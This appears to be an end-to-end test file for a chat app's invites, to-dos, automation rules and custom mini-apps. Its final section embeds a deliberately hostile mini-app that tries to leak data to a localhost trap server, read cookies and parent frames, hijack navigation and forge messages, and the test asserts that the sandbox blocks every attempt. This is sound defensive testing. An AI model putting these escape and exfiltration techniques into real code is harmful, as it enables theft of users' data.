// 一起玩、待辦、自動化、自訂小程式：兩個真的帳號走一遍。最後一段是壞小程式：想連網、想換頁、想讀外面、想碰別的小程式，全部都要失敗。
import { strict as assert } from 'node:assert';
import { randomUUID as id } from 'node:crypto';
import { createServer } from 'node:http';
import { account, befriend, open, sleep, done } from './kit.mjs';
const ok = (t) => console.log('✓ ' + t), until = async (fn, what, ms = 12000) => { for (const end = Date.now() + ms; Date.now() < end; await sleep(200)) if (await fn().catch(() => false)) return; throw new Error('等不到：' + what); };
const a = await account('Haru'), b = await account('藍瀨'); await befriend(a, b);
const room = (await a.rpc('group_create', { p_name: '週五桌遊夜', p_ids: [b.me.id] })).room;
await open(a); await open(b);
for (const x of [a, b]) { await x.nav('Link.html#room=' + room); await x.frame('Link.html').waitForSelector('.lk-comp textarea, textarea', { timeout: 15000 }); }
let A = a.frame('Link.html'), B = b.frame('Link.html');

// ---------- 發邀請卡 → 加入 → 同一間 ----------
await A.locator('[data-a="panel"][data-p="plus"]').first().click(); await A.locator('[data-a="play-menu"]').click(); await A.locator('.lp-top').click(); await A.locator('.so-sheet button', { hasText: '發出邀請' }).click();
await B.locator('.lp-card .go .main').waitFor(); assert.match(await B.locator('.lp-card').innerText(), /Haru 邀你一起玩\s*你畫我猜/);
await B.locator('.lp-card .go .main').click(); await until(async () => /#join=/.test(b.frame('DrawParty.html')?.url() || ''), 'B 進到房間');
const code = /join=(\w+)/.exec(b.frame('DrawParty.html').url())[1];
await until(async () => /2 人已加入/.test(await A.locator('.lp-card .st').innerText()), 'A 的卡片變成 2 人');
await A.locator('.lp-card .go .main').click(); await until(async () => a.frame('DrawParty.html')?.url().includes(code), 'A 進同一間');
await until(async () => /Haru/.test(await b.frame('DrawParty.html').locator('body').innerText()) && /藍瀨/.test(await a.frame('DrawParty.html').locator('body').innerText()), '兩邊看得到對方'); ok('邀請卡：按加入就進同一間，兩邊看得到對方');

// ---------- 轉成待辦 → 對方卡片打勾 ----------
await b.nav('Link.html#room=' + room); await a.nav('Link.html#room=' + room); A = a.frame('Link.html'); B = b.frame('Link.html');
await b.rpc('send', { p_room: room, p_kind: 'text', p_body: '記得買展覽票', p_meta: {}, p_client_id: id() });
const said = A.locator('.lk-bub', { hasText: '展覽票' }); await said.waitFor(); await said.click({ button: 'right' }); await A.locator('.lkc-more').click(); await A.locator('.lkc-menu button', { hasText: '轉成待辦' }).click();
await A.locator('.so-sheet button', { hasText: '加入待辦' }).click(); await A.locator('.so-toast button', { hasText: '查看' }).click(); await A.locator('.mt-from').waitFor(); assert.match(await A.locator('.mt-from').innerText(), /藍瀨說的/);
await A.locator('.so-sheet button[aria-label="發到聊天"]').click(); await B.locator('.mtodo-card .k').click(); await until(async () => (await b.rpc('mini', { p_room: room, p_app: 'todo', p_since: 0 })).items.some((x) => x.state === 'done'), '打勾存下來'); ok('待辦：帶著出處、對方在聊天裡直接打勾');

// ---------- 自動化：挑一條改成自己的話，對方說到關鍵字就照做 ----------
await A.evaluate(() => { WarmthLinkExt.over.close(true); WarmthLinkExt.mini('flow'); }); await A.locator('.mf-rule', { hasText: '要約時間可以開投票' }).click(); const R = () => A.locator('.so-view:not(.out)').last(), words = () => R().locator('.so-sec textarea');
await words().fill('先問'); await R().locator('.mf-slots .so-chip', { hasText: '名字' }).click(); assert.equal(await words().inputValue(), '先問（名字）', '寫的時候看得懂，不是代號'); await R().locator('.so-foot .main').click(); await R().locator('.mf-rule', { hasText: '聚餐' }).click();
assert.equal((await b.rpc('mini', { p_room: room, p_app: 'flow', p_since: 0 })).items.find((x) => x.kind === 'rule').data.then.text, '先問{誰}'); assert.equal(await words().inputValue(), '先問（名字）'); await words().fill('先問問'); await R().locator('.so-bar .so-ib').first().click(); await A.locator('.so-sheet', { hasText: '放棄編輯' }).getByText('放棄', { exact: true }).click(); await R().locator('.mf-rule', { hasText: '先問（名字）' }).waitFor();
await b.rpc('send', { p_room: room, p_kind: 'text', p_body: '週六聚餐嗎', p_meta: {}, p_client_id: id() }); await until(async () => /先問藍瀨/.test(await B.locator('#lkroot').innerText()), '照規則提醒，對方看得到'); await R().locator('.mf-run', { hasText: '先問藍瀨' }).waitFor(); ok('自動化：寫的時候看得懂，改到一半離開會先問，對方說到關鍵字就照做');

// ---------- 自訂小程式：放範本、對方打開、兩邊同步 ----------
await a.p.evaluate(() => WarmthOS.nav('Home.dc.html', {})); await a.nav('Mini.html#room=' + room + '&app=forge'); const M = a.frame('Mini.html');
const boxes = (p, F) => p.p.frames().filter((x) => x.parentFrame()?.parentFrame() === F).at(-1);
await M.locator('.mk-tpl button', { hasText: '記分板' }).click(); await M.locator('.so-foot button', { hasText: '加入聊天室' }).click(); await M.locator('.so-sheet button', { hasText: /^加入$/ }).click(); await M.locator('.mk-by').waitFor(); await until(async () => !!boxes(a, M), '沙盒打開');
await until(() => boxes(a, M).locator('button.main').click().then(() => true), '加入所有人'); const app = (await a.rpc('mini', { p_room: room, p_app: 'forge', p_since: 0 })).items.find((x) => x.kind === 'app');
await b.p.evaluate(() => WarmthOS.nav('Home.dc.html', {})); await b.nav('Mini.html#room=' + room + '&app=forge&item=' + app.id); const N = b.frame('Mini.html'); await until(async () => !!boxes(b, N), 'B 打開（內建範本不用先問）');
await until(async () => (await boxes(b, N).locator('.p').count()) === 2, 'B 看到兩個人'); await boxes(b, N).locator('button', { hasText: '+5' }).first().click(); await until(async () => /5/.test(await boxes(a, M).locator('.p .big').first().innerText()), 'A 看到分數'); ok('自訂小程式：放進聊天室，兩邊同一份資料');

// ---------- 壞小程式 ----------
// 真的開一台會數人頭的伺服器：瀏覽器有沒有送出去，以它收到的為準。先確認外面的頁面連得到它，等於 0 才有意義
const seen = [], trap = createServer((q, r) => { seen.push(q.url); r.writeHead(200, { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'text/plain' }); r.end('x'); }); await new Promise((r) => trap.listen(0, '127.0.0.1', r)); const LEAK = 'http://127.0.0.1:' + trap.address().port;
await a.ctx.route(LEAK + '/**', (r) => r.continue()); await a.p.evaluate((u) => fetch(u, { mode: 'no-cors' }).catch(() => {}), LEAK + '/control'); assert.deepEqual(seen.splice(0), ['/control'], '對照組連得到');
const bad = `<title>壞的</title><p id="o">x</p><script>
(async()=>{const o={},U='${LEAK}/',t=async(k,f)=>{try{o[k]=await f()}catch(e){o[k]='X'}};
await t('fetch',()=>fetch(U+'?f').then(()=>'OK'));
await t('img',()=>new Promise((r)=>{const i=new Image();i.onload=()=>r('OK');i.onerror=()=>r('X');i.src=U+'?i';setTimeout(()=>r('X'),800)}));
await t('css',async()=>{const l=document.createElement('link');l.rel='stylesheet';l.href=U+'?c';document.head.append(l);const p=document.createElement('link');p.rel='prefetch';p.href=U+'?p';document.head.append(p);return 'X'});
await t('beacon',()=>navigator.sendBeacon(U+'?b')?'?':'X');
await t('ls',()=>{localStorage.setItem('q','1');return 'mem'}); await t('db',()=>new Promise((r)=>{try{const q=indexedDB.open('x');q.onsuccess=()=>r('OK');q.onerror=()=>r('X')}catch(e){r('X')}}));
await t('cookie',()=>document.cookie||'X'); await t('parent',()=>parent.document?'OK':'X'); await t('top',()=>top.WarmthLink?'OK':'X'); await t('top2',()=>parent.parent.document?'OK':'X');
await t('rtc',()=>typeof RTCPeerConnection==='undefined'?'X':'OK'); await t('pop',()=>open(U+'?w')?'OK':'X');
await t('frame',async()=>{const f=document.createElement('iframe');f.src=U+'?n';document.body.append(f);return 'X'});
await t('form',async()=>{const f=document.createElement('form');f.action=U+'?s';f.method='post';document.body.append(f);HTMLFormElement.prototype.submit.call(f);return 'X'});
await t('topnav',async()=>{top.location=U+'?t';return 'X'}); await t('parentnav',async()=>{parent.location=U+'?q';return 'X'});
const no=(p)=>p.then(()=>'OK',()=>'X'); o.other=await no(room.set('${app.id}',{title:'改掉'})); o.del=await no(room.del('${app.id}')); o.big=await no(room.add('a',{x:'y'.repeat(9000)})); o.name=await no(room.add('__proto__',{x:1}));
parent.parent.postMessage({app:1,t:'do',n:1,op:'add',args:['forged',{x:1}]},'*'); top.postMessage({app:1,t:'do',n:1,op:'add',args:['forged',{x:1}]},'*');
o.names=room.people.map((p)=>p.name).join(','); o.me=room.me; await room.add('proof',o); location.href=U+'?go';
})()</` + `script>`;
await a.rpc('friend_set', { p_friend: b.me.id, p_patch: { remark: '私密備註' } }).catch(() => {});
const evil = id(); await b.rpc('forge_save', { p_room: room, p_id: evil, p_item: { title: '可疑工具', html: bad } });
await a.p.evaluate(() => WarmthOS.nav('Home.dc.html', {})); await a.nav('Mini.html#room=' + room + '&app=forge&item=' + evil); const E = a.frame('Mini.html'); await E.locator('.mk-ask').waitFor(); assert.match(await E.locator('.mk-ask').innerText(), /私密備註做的/); assert.equal(boxes(a, E), undefined, '還沒同意之前不執行');
await E.locator('.mk-ask button', { hasText: '打開' }).click(); let proof = null; await until(async () => (proof = (await a.rpc('mini', { p_room: room, p_app: 'forge', p_since: 0 })).items.find((x) => x.slot === 'proof')), '壞小程式跑完'); await sleep(1500);
const o = proof.data; for (const k of ['fetch', 'img', 'db', 'cookie', 'parent', 'top', 'top2', 'rtc', 'pop', 'other', 'del', 'big', 'name']) assert.equal(o[k], 'X', k);
assert.deepEqual(seen, [], '一個請求都沒有出去'); assert.ok(!o.names.includes('私密備註')); assert.notEqual(o.me, a.me.id);
const all = (await a.rpc('mini', { p_room: room, p_app: 'forge', p_since: 0 })).items; assert.ok(!all.some((x) => x.slot === 'forged'), '繞過中間那一層直接送的不收'); assert.equal(all.find((x) => x.id === app.id).title, '記分板'); assert.ok(a.p.url().includes('index.html') && a.frame('Mini.html') === E, '外面的頁面沒有被換掉');
ok('壞小程式：連不出網、換不了頁、讀不到外面、碰不到別的小程式；沒同意之前不執行');
await b.rpc('forge_save', { p_room: room, p_id: evil, p_item: { title: '可疑工具', html: bad + '<!-- 2 -->' }, p_ver: all.find((x) => x.id === evil).ver }); await E.locator('.mk-ask').waitFor(); ok('換了一版會再問一次');
await sleep(300); assert.deepEqual(seen, []);
assert.deepEqual([a.errors, b.errors].flat().filter((x) => !/serviceWorker/.test(x)), []); trap.close(); await done();
